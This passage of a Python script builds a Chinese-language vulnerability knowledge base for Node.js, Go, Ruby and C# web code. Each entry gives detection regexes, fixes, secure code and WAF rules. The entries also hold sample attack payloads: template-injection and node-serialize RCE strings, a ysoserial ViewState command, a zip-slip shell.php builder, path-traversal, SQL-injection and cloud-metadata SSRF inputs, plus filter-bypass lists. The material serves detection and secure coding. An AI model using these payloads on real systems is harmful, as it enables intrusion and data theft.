 "禁止用户输入进入模板源码；EJS 设置 delimiter 与 _with=false，Handlebars 用受限 helper 白名单。",
 "app.get('/hello', (req,res)=>{\n  res.render('hello', { name: String(req.query.name).slice(0,32) });\n});",
 "javascript",
 "用户输入只能是模板变量，不能是模板源码。",
 "<%= global.process.mainModule.require('child_process').execSync('id') %>\n"
 "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}...{{/with}}{{/with}}{{/with}}",
 "if (body matches '<%[=\\-]?.*(process|require)|\\.constructor\\.constructor'): block", "", "",
 "<%=,process.mainModule,require(",
 "模板与数据分离；WAF 拦截 EJS 语法与 constructor 链。",
 ["<%= 大小写/空格", "#{ } Pug 插值", "Handlebars 原型链 helper"],
 "误报：模板文件内正常 EJS 语法不构成风险。",
 "ssti,nodejs,ejs,handlebars,rce",
 ["https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection"] ))

D.append(T("Node.js 原型污染 → RCE","prototype-pollution","nodejs","critical",
 "__proto__ / constructor.prototype 合并（lodash.merge、Object.assign 深拷贝）污染 Object.prototype，"
 "再配合 child_process 的 shell 选项或 EJS 的 outputFunctionName 升级为 RCE。",
 ["lodash.merge","Object.assign","__proto__","constructor.prototype"],
 ["merge(","__proto__","constructor.prototype"],
 ["req.body","JSON.parse"],
 [R("kbnode-proto-1","不安全的深合并","regex",
    r"(merge|extend|defaultsDeep|assign)\s*\(\s*[^,]+,\s*(req\.(body|query)|JSON\.parse)","high",1,
    "合并用户可控对象，存在原型污染"),
  R("kbnode-proto-2","__proto__ 键","keyword",r"__proto__|constructor\s*\.\s*prototype","high",2,
    "出现原型链键名"),
  R("kbnode-proto-3","危险汇聚点","regex",r"(child_process|execSync|spawnSync)[\s\S]{0,120}(shell|env)","medium",3,
    "原型污染可影响 child_process 选项")],
 "合并前删除危险键：if (k==='__proto__'||k==='constructor'||k==='prototype') continue;",
 "用 Object.create(null) 作为容器；用 JSON Schema 校验入参；\n"
 "Object.freeze(Object.prototype)；升级 lodash ≥ 4.17.21。",
 "const safe = Object.create(null);\nfor (const [k,v] of Object.entries(req.body)) {\n"
 "  if (['__proto__','constructor','prototype'].includes(k)) continue;\n  safe[k] = v;\n}",
 "javascript",
 "原型污染本身是逻辑问题，配合汇聚点可 RCE。",
 "POST /api/merge {\"__proto__\":{\"shell\":\"node\",\"NODE_OPTIONS\":\"--require /proc/self/environ\","
 "\"env\":{\"EVIL\":\"console.log(require('child_process').execSync('id').toString())\"}}}",
 "if (body matches '__proto__|constructor.*prototype'): block", "", "", "__proto__,constructor.prototype",
 "过滤危险键；冻结原型；升级 lodash；WAF 拦截 __proto__。",
 ["constructor[prototype]", "__proto__ 用 JSON 数组绕过", "Object.prototype 通过 merge 递归"],
 "误报：业务对象中正常出现 constructor 字段极少。",
 "prototype-pollution,nodejs,rce",
 ["https://github.com/BlackFan/client-side-prototype-pollution"] ))

D.append(T("Node.js 命令执行（child_process 拼接）","rce","nodejs","critical",
 "exec/execSync 走 shell 解析，拼接用户输入可注入 ; | && $( ) ` `；spawn 默认不走 shell 但也可能被污染选项影响。",
 ["child_process.exec","execSync","spawn","execFile"],
 ["exec(","execSync(","spawn("],
 ["req.query","req.body","req.params"],
 [R("kbnode-rce-1","exec 拼接输入","regex",
    r"(exec|execSync)\s*\(\s*(`[^`]*\\$\{|[^)]*\+\s*req\.)","critical",1,"exec 模板字符串/拼接含请求数据"),
  R("kbnode-rce-2","exec 使用变量","regex",r"(exec|execSync)\s*\(\s*[a-z_]\w*\s*[,)]","high",2,
    "exec 参数为变量，需确认来源"),
  R("kbnode-rce-3","shell:true","regex",r"shell\s*:\s*true","medium",3,"spawn 开启 shell，参数需转义")],
 "改用 execFile('ls', ['-l', dir]) 或 spawn 传数组参数。",
 "使用 execFile/spawn 数组传参；必须拼 shell 时用 shell-quote 转义并对参数做白名单正则。",
 "const { execFile } = require('child_process');\n"
 "if (!/^[\\w./-]{1,64}$/.test(dir)) return res.status(400).end();\n"
 "execFile('ls', ['-l', dir], { timeout: 3000 }, (e, out) => res.send(out));",
 "javascript",
 "exec 走 shell，必须改 execFile/spawn 数组传参。",
 "?host=127.0.0.1;id\n?host=$(id)\n?host=`id`",
 "if (param matches '[;|&`$()\\n]'): block", "", "", "exec(,execSync(,shell:true",
 "execFile + 白名单正则；WAF 拦截 shell 元字符。",
 ["$IFS", "\\n 换行", "base64 解码执行", "node -e"],
 "误报：exec 参数为常量时不构成风险。",
 "rce,nodejs,command-injection",
 ["https://nodejs.org/api/child_process.html#child_processexeccommand-options-callback"] ))

D.append(T("Node.js 路径穿越（path.join / sendFile）","lfi","nodejs","high",
 "path.join(base, req.query.f) 遇 ../ 会逃出 base；res.sendFile(userPath)、fs.readFile 同理，可读源码与 flag。",
 ["fs.readFile","res.sendFile","path.join","path.resolve"],
 ["path.join(","res.sendFile(","readFile("],
 ["req.query","req.params"],
 [R("kbnode-lfi-1","path.join 拼接请求","regex",
    r"path\.(join|resolve)\s*\([^)]*req\.(query|params|body)","high",1,"路径拼接含请求数据"),
  R("kbnode-lfi-2","sendFile 使用请求","regex",r"(sendFile|readFile|createReadStream)\s*\(\s*(req\.|path\.join)","high",1,
    "文件读取路径来自请求"),
  R("kbnode-lfi-3","缺少归一化校验","regex",r"path\.normalize\s*\([^)]*req\.","medium",3,
    "仅 normalize 未做前缀校验，仍可穿越")],
 "const p = path.resolve(base, name); if (!p.startsWith(base + path.sep)) return 403;",
 "用 fs.realpathSync 解析符号链接后再校验前缀；文件名改用 uuid 存储，读文件走 ID 查库。",
 "const base = path.resolve('/data/files');\nconst p = path.resolve(base, String(name));\n"
 "if (!p.startsWith(base + path.sep)) return res.status(403).end();\nres.sendFile(p);",
 "javascript",
 "路径参数必须 resolve + 前缀校验，或改为 ID 映射。",
 "?file=../../../../etc/passwd\n?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd",
 "if (param matches '(\\.\\./|%2e%2e)'): block", "", "", "../,%2e%2e,etc/passwd",
 "resolve + 前缀校验；WAF 拦截 ../。",
 ["....//", "..%2f", "%252e%252e%252f 双重编码", "符号链接指向 /etc"],
 "误报：路径常量拼接无风险。",
 "lfi,nodejs,path-traversal",
 ["https://cwe.mitre.org/data/definitions/22.html"] ))

D.append(T("Node.js NoSQL 注入（MongoDB 操作符）","nosqli","nodejs","high",
 "直接把 req.body 传给 find()/findOne() 时，传入 {\"$ne\":null}、{\"$gt\":\"\"} 或 {\"$regex\":\"^a\"} 可绕过登录或拖库。",
 ["collection.find","findOne","$where"],
 ["find(","findOne(","$where"],
 ["req.body","req.query"],
 [R("kbnode-nosql-1","请求体直接进查询","regex",
    r"(find|findOne|updateOne|deleteOne|countDocuments)\s*\(\s*(req\.(body|query)|JSON\.parse)","critical",1,
    "查询条件直接使用请求体"),
  R("kbnode-nosql-2","$where 使用","keyword",r"\$where","high",2,"使用 $where 可执行 JS"),
  R("kbnode-nosql-3","未校验对象类型","regex",r"(username|password)\s*:\s*req\.body\.","high",2,
    "认证字段直接取请求体，可能为对象而非字符串")],
 "强制类型：String(req.body.username)；拒绝对象/数组入参。",
 "用 Joi/zod 做 schema 校验（类型 string）；查询前把关键字段 cast 成字符串；禁用 $where。",
 "const schema = z.object({ username: z.string().max(64), password: z.string().max(128) });\n"
 "const { username, password } = schema.parse(req.body);\nconst u = await db.collection('users').findOne({ username });",
 "javascript",
 "认证字段必须校验为字符串，否则操作符注入绕过登录。",
 "POST /login {\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}\n"
 "{\"username\":\"admin\",\"password\":{\"$regex\":\"^a\"}}",
 "if (body matches '\\$ne|\\$gt|\\$regex|\\$where'): block", "", "", "$ne,$gt,$regex,$where",
 "schema 校验强制类型；WAF 拦截 $ 操作符。",
 ["$ne 换 $not", "$regex 逐字符爆破", "$where 执行 JS"],
 "误报：业务查询确实需要操作符时应显式白名单。",
 "nosqli,nodejs,mongodb",
 ["https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection"] ))

D.append(T("Node.js 不安全反序列化（node-serialize / funcster）","deserialization","nodejs","critical",
 "node-serialize 的 unserialize() 会 eval 反序列化出的函数体（_$$ND_FUNC$$_），"
 "传入构造的 payload 直接 RCE；funcster、cryo 同理。",
 ["node-serialize","unserialize","eval"],
 ["unserialize(","_$$ND_FUNC$$_","funcster"],
 ["req.body","req.cookies"],
 [R("kbnode-deser-1","unserialize 使用","regex",r"(node-serialize|serialize)\.unserialize\s*\(|unserialize\s*\(\s*(req\.|cookie)","critical",1,
    "对不可信数据调用 unserialize"),
  R("kbnode-deser-2","函数序列化特征","keyword",r"_\$\$ND_FUNC\$\$_","critical",1,"node-serialize 的函数标记"),
  R("kbnode-deser-3","eval 解析数据","regex",r"eval\s*\(\s*['\"]\(\s*['\"]\s*\+","high",2,
    "eval 拼接字符串，典型反序列化实现")],
 "改用 JSON.parse；session 用签名 cookie（cookie-session）。",
 "移除 node-serialize/funcster 依赖；状态传输统一 JSON + HMAC 签名；\n"
 "如必须兼容旧格式，先 HMAC 校验再反序列化，且反序列化在受限 vm 中执行。",
 "const data = JSON.parse(Buffer.from(req.cookies.state, 'base64').toString());\n"
 "if (!hmac.verify(req.cookies.sig, JSON.stringify(data))) return res.status(400).end();",
 "javascript",
 "node-serialize 反序列化会 eval，必须换 JSON + 签名。",
 "{\"rce\":\"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(e,o){console.log(o)})}()\"}",
 "if (body contains '_$$ND_FUNC$$_'): block", "", "", "_$$ND_FUNC$$_,unserialize(",
 "移除不安全库；JSON + 签名；WAF 拦截 _$$ND_FUNC$$_。",
 ["base64 包裹 payload", "cookie 中传递", "嵌套在数组里"],
 "误报：无。",
 "deserialization,nodejs,rce",
 ["https://github.com/luin/serialize/issues"] ))

D.append(T("JWT 校验缺陷（alg=none / 弱密钥 / kid 注入）","jwt","mixed","high",
 "服务端未固定算法时可用 alg:none 伪造；HS256 弱密钥可爆破；kid 参数可注入路径或 SQL，"
 "jku/x5u 可指向攻击者 JWKS。",
 ["jwt.verify","jsonwebtoken","PyJWT","jose"],
 ["jwt.verify(","decode(","algorithms"],
 ["Authorization: Bearer","cookie"],
 [R("kbjwt-1","未固定算法","regex",r"(jwt\.verify|pyjwt\.decode)\s*\(","high",1,
    "校验时未显式指定 algorithms"),
  R("kbjwt-2","允许 none","keyword",r"algorithms?\s*[:=]\s*\[?['\"]none['\"]","critical",1,"显式允许 none 算法"),
  R("kbjwt-3","kid 参与拼接","regex",r"kid[\s\S]{0,60}(readFile|query|exec|path\.join)","high",2,
    "kid 被用于文件/SQL/命令，存在注入")],
 "jwt.verify(token, key, { algorithms: ['HS256'] }) —— 必须显式指定算法。",
 "固定算法 + 强随机密钥（≥32 字节）；kid 只做映射表查表；jku/x5u 白名单域名；\n"
 "校验 exp/nbf/iss/aud，拒绝 alg 为 none。",
 "const payload = jwt.verify(token, SECRET, {\n  algorithms: ['HS256'], issuer: 'app', audience: 'web'\n});",
 "javascript",
 "JWT 必须固定算法、强密钥、kid 查表。",
 "alg:none 伪造 admin\nHS256 弱密钥用 hashcat -m 16500 爆破\nkid=../../../../dev/null 配合空密钥签名",
 "if (token header alg == 'none'): reject", "", "", "alg:none,kid,jku",
 "固定算法白名单；强密钥；kid 查表；WAF 拦截 none 算法。",
 ["alg 大小写 None/NONE", "RS256→HS256 混淆用公钥当 HMAC key", "kid SQL 注入", "jku 指向攻击者"],
 "误报：decode 仅用于读取不校验时需单独判断。",
 "jwt,auth-bypass,weak-crypto",
 ["https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/"] ))

D.append(T("Node.js ORM 原始 SQL 注入（Sequelize / Knex / TypeORM）","sqli","nodejs","critical",
 "sequelize.query(`...${x}`)、knex.raw(拼接)、TypeORM 的 query() 拼接都会注入；"
 "Sequelize 的 where 传字符串也会被当作原始 SQL。",
 ["sequelize.query","knex.raw","query"],
 ["sequelize.query(","knex.raw(",".query("],
 ["req.query","req.body"],
 [R("kbnode-sqli-1","模板字符串进 SQL","regex",
    r"(query|raw)\s*\(\s*(`[^`]*\\$\{|[^)]*\+\s*req\.)","critical",1,"SQL 语句拼接请求数据"),
  R("kbnode-sqli-2","replacements 缺失","regex",r"sequelize\.query\s*\([^,)]*\)","medium",2,
    "sequelize.query 无 replacements，需确认是否拼接"),
  R("kbnode-sqli-3","where 传字符串","regex",r"where\s*:\s*(`|['\"][^'\"]*\\$\\{)", "high",2,
    "where 传字符串模板，会被当原始 SQL")],
 "sequelize.query('SELECT * FROM t WHERE id = ?', { replacements: [id], type: QueryTypes.SELECT })",
 "全部使用绑定参数（replacements / bind）；ORM 用对象条件；禁止模板字符串进 SQL。",
 "const rows = await sequelize.query(\n  'SELECT * FROM users WHERE id = :id',\n"
 "  { replacements: { id }, type: QueryTypes.SELECT }\n);",
 "javascript",
 "SQL 必须绑定参数，模板字符串拼接等于注入。",
 "?id=1 UNION SELECT username,password FROM users\n?id=1 AND SLEEP(3)",
 "if (param matches 'union\\s+select|sleep\\(|information_schema'): block", "", "",
 "union select,sleep,information_schema",
 "绑定参数；WAF 拦截 UNION/SLEEP。",
 ["/**/ 注释", "大小写", "%55NION 编码", "时间盲注"],
 "误报：query 使用占位符安全。",
 "sqli,nodejs,sequelize",
 ["https://sequelize.org/docs/v6/core-concepts/raw-queries/"] ))

# ---------------- Go ----------------
D.append(T("Go text/template 注入","ssti","go","high",
 "text/template 或 html/template 的 Parse(userInput) 会把用户输入当模板，"
 "可用 {{.}} 读数据，配合自定义函数或 {{printf \"%s\" (call .Fn)}} 影响逻辑；html/template 无法完全阻止信息泄露。",
 ["template.Parse","template.New","Parse"],
 ["template.Parse(","template.New(","ParseFiles("],
 ["r.URL.Query","body"],
 [R("kbgo-ssti-1","解析用户输入为模板","regex",
    r"template\.(New|Must)\s*\([^)]*\)\s*\.Parse\s*\(\s*(r\.|input|body|user)","critical",1,
    "模板源码来自用户输入"),
  R("kbgo-ssti-2","Parse 变量参数","regex",r"\.Parse\s*\(\s*[a-z]\w*\s*\)","high",2,
    "Parse 参数为变量，需确认来源"),
  R("kbgo-ssti-3","template.HTML 转换","regex",r"template\.HTML\s*\(\s*[a-z]\w*\s*\)","medium",3,
    "把变量标记为可信 HTML，可能 XSS")],
 "模板只从 embed/文件加载：template.ParseFS(embedded, \"tpl/*.html\")。",
 "用户输入只作为 Execute 的数据参数，永不作为模板源码；\n"
 "必须动态模板时用白名单语法或受限的占位符替换（strings.Replacer）。",
 "var tpls = template.Must(template.ParseFS(embeddedFiles, \"tpl/*.html\"))\n"
 "tpls.ExecuteTemplate(w, \"hello.html\", map[string]string{\"Name\": name})",
 "go",
 "用户输入只能是模板数据，不能是模板源码。",
 "?name={{.Password}} 泄露上下文\n?name={{printf \"%p\" .}}",
 "if (param matches '\\{\\{.*\\}\\}'): block", "", "", "{{,Parse(",
 "模板与数据分离；WAF 拦截 {{ }}。",
 ["{{ 与 }} 之间加空格", "{{/*comment*/}}", "嵌套 {{template}}"],
 "误报：模板文件内正常语法不构成风险。",
 "ssti,go,template",
 ["https://pkg.go.dev/text/template#hdr-Security_Model"] ))

D.append(T("Go GORM / database/sql 注入","sqli","go","high",
 "db.Raw(fmt.Sprintf(...))、db.Where(\"name = '\"+name+\"'\")、db.Exec 拼接都会注入；"
 "GORM 的 Where 传字符串且无占位符时同样危险。",
 ["db.Raw","db.Exec","db.Where","Query"],
 ["Raw(","Exec(","Where("],
 ["r.URL.Query","json body"],
 [R("kbgo-sqli-1","Raw/Exec 拼接","regex",
    r"\.(Raw|Exec|Query|QueryRow)\s*\(\s*(fmt\.Sprintf|`[^`]*\\$\{|[^)]*\+\s*(r\.|name|id))","critical",1,
    "SQL 语句拼接外部数据"),
  R("kbgo-sqli-2","Where 字符串拼接","regex",r"\.Where\s*\(\s*(\"[^\"]*\"\s*\+|fmt\.Sprintf)","critical",1,
    "Where 拼接字符串，无占位符"),
  R("kbgo-sqli-3","Sprintf 生成 SQL","regex",r"fmt\.Sprintf\s*\(\s*\"[^\"]*(SELECT|INSERT|UPDATE|DELETE)","high",2,
    "用 Sprintf 拼 SQL")],
 "db.Raw(\"SELECT * FROM t WHERE id = ?\", id)",
 "全部使用占位符 ? 或 :name 绑定；GORM 用结构体/Map 条件；禁止 Sprintf 进 SQL。",
 "var u User\ndb.Where(\"id = ?\", id).First(&u)\ndb.Raw(\"SELECT * FROM users WHERE id = ?\", id).Scan(&u)",
 "go",
 "SQL 必须占位符绑定，Sprintf 拼接等于注入。",
 "?id=1 UNION SELECT username,password FROM users\n?id=1 AND (SELECT 1 FROM (SELECT SLEEP(3))a)",
 "if (param matches 'union\\s+select|sleep\\('): block", "", "", "union select,Sprintf,Raw(",
 "占位符绑定；WAF 拦截 UNION/SLEEP。",
 ["/**/", "大小写", "编码绕过"],
 "误报：Raw 使用占位符安全。",
 "sqli,go,gorm",
 ["https://gorm.io/docs/security.html"] ))

D.append(T("Go zip/tar 解压穿越（Zip Slip）","archive-slip","go","high",
 "zip.File.Name 或 tar.Header.Name 含 ../ 时，filepath.Join(dst, name) 会写出目标目录，"
 "覆盖配置、写 crontab、覆盖模板实现 RCE。",
 ["zip.OpenReader","tar.NewReader","filepath.Join"],
 ["zip.OpenReader(","tar.NewReader(","filepath.Join("],
 ["上传的 zip/tar"],
 [R("kbgo-slip-1","解压未校验路径","regex",
    r"(zip|tar)\.[\s\S]{0,200}filepath\.Join\s*\([^)]*\)","high",1,"解压时直接 Join 条目名"),
  R("kbgo-slip-2","缺少 .. 检查","keyword",r"strings\.Contains\s*\(\s*\w*[Nn]ame\s*,\s*\"\.\.\"","medium",2,
    "仅字符串检查 ../，可被 ../ 变体绕过"),
  R("kbgo-slip-3","解压到 web 目录","regex",r"(extract|unzip)[\s\S]{0,80}(static|public|webroot|www)","high",2,
    "解压目标为 web 可执行目录")],
 "解压前校验：if !strings.HasPrefix(filepath.Clean(dst), base+string(os.PathSeparator)) { continue }",
 "用 filepath.Rel 校验相对路径不以 .. 开头；解压到临时目录后再移动到白名单子目录；\n"
 "拒绝绝对路径与符号链接条目。",
 "dst := filepath.Join(base, f.Name)\nrel, err := filepath.Rel(base, dst)\n"
 "if err != nil || strings.HasPrefix(rel, \"..\") || filepath.IsAbs(f.Name) { continue }",
 "go",
 "解压必须校验条目相对路径，否则任意写文件。",
 "# 构造 evil.zip 内含 ../../../../var/www/html/shell.php\npython3 -c \"import zipfile;z=zipfile.ZipFile('e.zip','w');z.writestr('../../shell.php','<?php');z.close()\"",
 "if (zip entry name contains '..' or starts with '/'): skip", "", "", "../,zip slip",
 "filepath.Rel 校验；拒绝绝对路径；解压到临时目录。",
 ["..\\ Windows 反斜杠", "..%2f 编码后由上层解码", "符号链接条目", "嵌套 zip"],
 "误报：解压到沙箱目录且条目白名单时安全。",
 "archive-slip,go,zip",
 ["https://security.snyk.io/research/zip-slip-vulnerability"] ))

D.append(T("Go 路径穿越（filepath.Join / http.FileServer）","lfi","go","high",
 "filepath.Join(base, userPath) 遇 ../../ 会逃出 base；http.FileServer(http.Dir(userDir)) 或 os.Open(拼接) 同理。",
 ["os.Open","http.FileServer","filepath.Join"],
 ["filepath.Join(","http.FileServer(","os.Open("],
 ["r.URL.Query","r.PathValue"],
 [R("kbgo-lfi-1","Join 拼接请求","regex",
    r"filepath\.Join\s*\([^)]*(r\.URL|r\.FormValue|r\.PathValue|query)","high",1,"路径拼接含请求数据"),
  R("kbgo-lfi-2","FileServer 动态目录","regex",r"http\.FileServer\s*\(\s*http\.Dir\s*\(\s*[a-z_]\w*","high",2,
    "FileServer 目录来自变量，可被穿越"),
  R("kbgo-lfi-3","os.Open 使用请求","regex",r"os\.(Open|ReadFile)\s*\(\s*(r\.|path\.Join|filepath\.Join)","high",2,
    "文件读取路径来自请求")],
 "p := filepath.Join(base, filepath.Clean(\"/\"+name)); if !strings.HasPrefix(p, base) { 403 }",
 "用 filepath.Clean 后再校验前缀；文件名 uuid 化；读文件改 ID 查库。",
 "name = filepath.Base(name) // 去掉所有目录部分\np := filepath.Join(base, name)\n"
 "if _, err := os.Stat(p); err != nil { http.NotFound(w, r); return }\nhttp.ServeFile(w, r, p)",
 "go",
 "路径参数必须 Base/Clean + 前缀校验。",
 "?file=../../../../etc/passwd\n?file=/etc/passwd",
 "if (param matches '(\\.\\./|%2e%2e)') : block", "", "", "../,etc/passwd",
 "filepath.Base 或 Clean + 前缀校验；WAF 拦截 ../。",
 ["%2e%2e%2f", "..%5c", "//etc/passwd 双斜杠"],
 "误报：路径常量拼接安全。",
 "lfi,go,path-traversal",
 ["https://cwe.mitre.org/data/definitions/22.html"] ))

D.append(T("Go SSRF（http.Get 无校验）","ssrf","go","high",
 "http.Get(userURL)、http.NewRequest 未限制协议与目标，可打内网服务与云元数据；"
 "http.Client 默认跟随重定向会绕过一次性校验。",
 ["http.Get","http.Post","http.NewRequest"],
 ["http.Get(","http.NewRequest(","http.Client"],
 ["r.URL.Query","json body"],
 [R("kbgo-ssrf-1","http.Get 使用请求数据","regex",
    r"http\.(Get|Post|PostForm|Head)\s*\(\s*(url|target|r\.|.*FormValue)","high",1,"请求目标来自用户输入"),
  R("kbgo-ssrf-2","NewRequest 变量 URL","regex",r"http\.NewRequest\w*\s*\(\s*\"[A-Z]+\"\s*,\s*[a-z_]\w*","high",2,
    "URL 来自变量，需确认来源"),
  R("kbgo-ssrf-3","默认客户端跟随重定向","regex",r"http\.(Get|Post)\s*\(","medium",3,
    "使用 DefaultClient，会跟随重定向")],
 "白名单域名 + 禁止重定向：client.CheckRedirect = func(...) error { return http.ErrUseLastResponse }",
 "解析域名后校验 IP 非私网/回环/链路本地；禁止 file/gopher 协议；\n"
 "出网走固定代理并限制响应大小与超时。",
 "u, err := url.Parse(raw)\nif err != nil || (u.Scheme != \"http\" && u.Scheme != \"https\") { 400 }\n"
 "ips, _ := net.LookupIP(u.Hostname())\nfor _, ip := range ips {\n"
 "  if ip.IsPrivate() || ip.IsLoopback() || ip.IsLinkLocalUnicast() { 400 }\n}",
 "go",
 "SSRF 必须协议 + 域名白名单 + 私网 IP 校验。",
 "?url=http://169.254.169.254/latest/meta-data/\n?url=http://127.0.0.1:6379/",
 "if (param matches '127\\.0\\.0\\.1|169\\.254|10\\.|192\\.168'): block", "", "",
 "169.254.169.254,gopher://",
 "白名单 + 私网校验 + 禁重定向；WAF 拦截元数据地址。",
 ["302 跳转", "DNS rebinding", "十进制 IP", "IPv6 [::1]"],
 "误报：URL 为常量安全。",
 "ssrf,go",
 ["https://owasp.org/www-community/attacks/Server_Side_Request_Forgery"] ))

# ---------------- Ruby / C# ----------------
D.append(T("Ruby ERB / YAML.load 反序列化与模板注入","ssti","ruby","critical",
 "ERB.new(userInput).result 直接执行 Ruby 代码；YAML.load 在 Psych<4 可实例化任意对象（Gem::Requirement 链）执行命令。",
 ["ERB.new","YAML.load","Marshal.load"],
 ["ERB.new(","YAML.load(","Marshal.load("],
 ["params","request.body"],
 [R("kbruby-1","ERB 渲染用户输入","regex",r"ERB\.new\s*\(\s*(params|user|input)","critical",1,
    "ERB 模板来自用户输入"),
  R("kbruby-2","YAML.load 不可信数据","regex",r"YAML\.load\s*\(","high",1,"YAML.load 可实例化任意对象，应改 safe_load"),
  R("kbruby-3","Marshal.load 外部数据","regex",r"Marshal\.load\s*\(","high",1,"Marshal 反序列化等价 RCE")],
 "YAML.load(x) → YAML.safe_load(x)；ERB 只渲染文件模板。",
 "使用 YAML.safe_load(x, permitted_classes: [Symbol])；禁止 Marshal 处理外部数据；\n"
 "ERB 模板固定从 views 目录读取，用户数据仅作为 binding 变量。",
 "data = YAML.safe_load(raw, permitted_classes: [Symbol], aliases: true)\n"
 "erb = ERB.new(File.read('views/msg.erb'))\nhtml = erb.result_with_hash(name: params[:name])",
 "ruby",
 "Ruby 的 YAML.load 与 ERB 都能直接执行代码。",
 "ERB: <%= `id` %>\nYAML: !ruby/object:Gem::Requirement ...",
 "if (body matches '<%=|!ruby/object'): block", "", "", "<%=,!ruby/object,YAML.load",
 "safe_load；禁止 Marshal；ERB 模板固定。",
 ["YAML.load 别名 YAML.unsafe_load", "Marshal base64 传递", "ERB trim_mode 变形"],
 "误报：YAML.load 用于可信配置文件属常见。",
 "ruby,ssti,deserialization",
 ["https://ruby-doc.org/stdlib/libdoc/psych/rdoc/Psych.html"] ))

D.append(T("C# / ASP.NET ViewState 与 BinaryFormatter 反序列化","deserialization","csharp","critical",
 "ViewState 未启用 MAC（enableViewStateMac=false）或 machineKey 泄露可伪造 ViewState 打 gadget；"
 "BinaryFormatter/NetDataContractSerializer/LosFormatter 反序列化外部数据直接 RCE。",
 ["BinaryFormatter","LosFormatter","ObjectStateFormatter","ViewState"],
 ["BinaryFormatter","enableViewStateMac","machineKey"],
 ["__VIEWSTATE","POST body"],
 [R("kbcsharp-1","BinaryFormatter 使用","keyword",r"BinaryFormatter|LosFormatter|ObjectStateFormatter","critical",1,
    "使用不安全序列化器"),
  R("kbcsharp-2","ViewState MAC 关闭","regex",r"enableViewStateMac\s*=\s*\"?false","critical",1,
    "关闭 ViewState MAC 可伪造 ViewState"),
  R("kbcsharp-3","machineKey 硬编码","regex",r"<machineKey[^>]*validationKey=\"[0-9A-Fa-f]{32,}\"","high",2,
    "machineKey 硬编码在 web.config，泄露即可伪造")],
 "删除 enableViewStateMac=false；用 <machineKey> 自动生成并保护。",
 "升级 .NET ≥ 4.8 并使用 System.Text.Json；禁用 BinaryFormatter（.NET 5+ 默认抛异常）；\n"
 "ViewState 开启 MAC 与加密，machineKey 用 DPAPI/KeyVault 管理。",
 "<pages enableViewStateMac=\"true\" viewStateEncryptionMode=\"Always\" />\n"
 "// 序列化改用 System.Text.Json\nvar obj = JsonSerializer.Deserialize<MyDto>(json);",
 "csharp",
 "ViewState 与 BinaryFormatter 都是已知 RCE 通道，必须禁用。",
 "ysoserial.exe -p ViewState -g TextFormattingRunProperties -c \"cmd /c whoami\" "
 "--validationalg=SHA1 --validationkey=<key> --generator=<gen> --viewstate=<vs> --path=/ --apppath=/",
 "if (__VIEWSTATE length > 100000): warn", "", "", "__VIEWSTATE,BinaryFormatter,machineKey",
 "开启 ViewState MAC；禁用 BinaryFormatter；machineKey 外置。",
 ["machineKey 从 web.config 备份泄露", "ViewState 分块", "通过 __VIEWSTATEGENERATOR 计算"],
 "误报：BinaryFormatter 仅用于内部可信缓存时风险较低。",
 "csharp,viewstate,deserialization,rce",
 ["https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide"] ))

p=os.path.join(OUT,"08-knowledge-java-node-go.json")
json.dump(D,open(p,"w",encoding="utf-8"),ensure_ascii=False,indent=1)
ids=[r["rule_id"] for t in D for r in t["match_rules"]]
print("templates:",len(D),"rules:",len(ids),"dup:",len(ids)-len(set(ids)),"bytes:",os.path.getsize(p))
print("lookahead:",[r["rule_id"] for t in D for r in t["match_rules"] if any(x in r["pattern"] for x in ("(?!","(?=","(?<"))])
